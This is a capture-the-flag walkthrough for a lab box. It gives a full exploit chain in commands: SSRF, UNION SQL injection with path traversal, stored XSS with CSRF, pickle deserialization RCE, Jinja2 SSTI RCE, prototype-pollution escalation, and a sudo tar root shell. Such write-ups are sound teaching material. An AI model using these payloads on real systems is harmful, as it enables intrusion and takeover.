# Build Six: Platform Rewrite — live walkthrough

Verified for real on 2026-12-17: provisioned a real instance through
`ctf-orchestrator` (`docker` backend) with a throwaway `team_secret`,
walked every stage via genuine exploitation (including real
`pickle.loads()` RCE and real Jinja2 `render_template_string()` RCE,
not simulated), and cross-checked all 10 flag values against the
platform's HMAC formula. **No bugs found; nothing changed.**

This box's refresher flags each have a documented second route
(XXE for flag 2, OS command injection for flag 3, both reusing Build
Five's still-live endpoints) — only the primary route is shown below.

## Full verified chain (primary route per flag)

```
docker run -d -e CTF_SECRET=<team_secret> -p 5000:5000 -p 22:22 ctf-boxes/palimpsest-legendary-platformrewrite:latest
```

**Flag 1** — info disclosure/IDOR/CORS refresher leaks the internal
control-plane's address and auth token, but this time the flag itself
lives ONLY behind an SSRF through `/webhooks/verify` — the IDOR
response no longer hands it over directly:
```
curl http://<host>:5000/api/account/2
# -> leaks admin_token, internal_platform_token, sync_svc's SSH password (no flag here this time)
curl -X POST http://<host>:5000/webhooks/verify -H "Content-Type: application/json" \
  -d '{"url": "http://127.0.0.1:8600/internal/platform-status?auth=platform-ctrl-plane-ae77d1"}'   # Flag 1
```

**Flag 2** — SQLi (UNION) leaks a stored path, chained into path
traversal, pointed at a disguised upload:
```
curl -G http://<host>:5000/search-exports --data-urlencode \
  "q=%zzz' UNION SELECT 999,path,path FROM platform_exports-- "
curl "http://<host>:5000/download?file=/app/static/uploads/seller_1_legacy-catalog-icon.png.xml"   # Flag 2
```

**Flag 3** — business-logic flaw (client-trusted credits, must go
non-negative) gates a CSRF-able "verify seller" action, which unlocks
a stored-XSS exfil target:
```
curl -X POST http://<host>:5000/platform/credits-adjust -H "Content-Type: application/json" \
  -d '{"seller_id": 1, "items": [{"price": 1, "qty": 10}]}'
curl "http://<host>:5000/admin/verify-seller?seller_id=1" -b "admin_token=platform-rewrite-admin-review-7c31"
curl -X POST http://<host>:5000/product/1/review \
  --data-urlencode "author=attacker" \
  --data-urlencode "body=<script>document.getElementById('exfil-slot').textContent=(document.getElementById('admin-secret')||{}).textContent||'none';</script>"
curl -X POST http://<host>:5000/admin/run-review-bot -b "admin_token=platform-rewrite-admin-review-7c31" -d "product_id=1"
curl http://<host>:5000/admin/bot-result -b "admin_token=platform-rewrite-admin-review-7c31"   # Flag 3
```

**Flag 4** — insecure deserialization: "restore my saved cart" runs
`pickle.loads()` on a client-supplied base64 blob with zero
restriction. A `__reduce__` gadget runs real code the instant the
server unpickles it:
```python
import pickle, base64, subprocess

class Exploit:
    def __reduce__(self):
        return (subprocess.check_output, (["cat", "/app/data/.rewrite/cart_restore_secret.txt"],))

blob = base64.b64encode(pickle.dumps(Exploit())).decode()
```
```
curl -X POST http://<host>:5000/cart/restore -H "Content-Type: application/json" \
  -d "{\"cart_blob\": \"$blob\"}"   # Flag 4, inside the returned "cart" value
```

**Flag 5** — SSTI: "preview this email template" renders
attacker-supplied Jinja2 through unsandboxed `render_template_string()`.
Walk Jinja2's own object graph back to Python builtins for real code
execution:
```
curl -X POST http://<host>:5000/seller/1/email-template/preview -H "Content-Type: application/json" \
  -d '{"template": "{{ self.__init__.__globals__.__builtins__.__import__(\"subprocess\").check_output([\"cat\",\"/app/data/.rewrite/ssti_secret.txt\"]) }}"}'   # Flag 5
```

**Flag 6** — Python-native prototype-pollution analogue: "account
preferences" recursively merges client JSON with no key filtering,
including an unguarded `__proto__` escape hatch straight into a
*shared* defaults object:
```
curl -X POST http://<host>:5000/account/999/preferences -H "Content-Type: application/json" \
  -d '{"settings": {"__proto__": {"is_admin": true}}}'
curl http://<host>:5000/account/1/dashboard   # a completely unrelated account now reports admin_secret = Flag 6
```

**Flags 7 & 8** — SSH in with the password leaked via Flag 1's IDOR:
```
ssh sync_svc@<host>   # password: Rewrite2025!
cat user.txt    # Flag 7
cat notes.txt   # Flag 8 + the sudo/tar hint
sudo -l         # (ALL) NOPASSWD: /usr/bin/tar
```

**Flags 9 & 10** — GTFOBins `tar`, checkpoint-exec to a full root
shell:
```
sudo tar -cf /dev/null /root/root.txt --checkpoint=1 --checkpoint-action=exec=/bin/sh
id                                # uid=0(root)
cat /var/log/palimpsest_ops.log   # Flag 9
cat /root/root.txt                # Flag 10
```

All 10 values matched the independently-computed HMAC formula exactly.
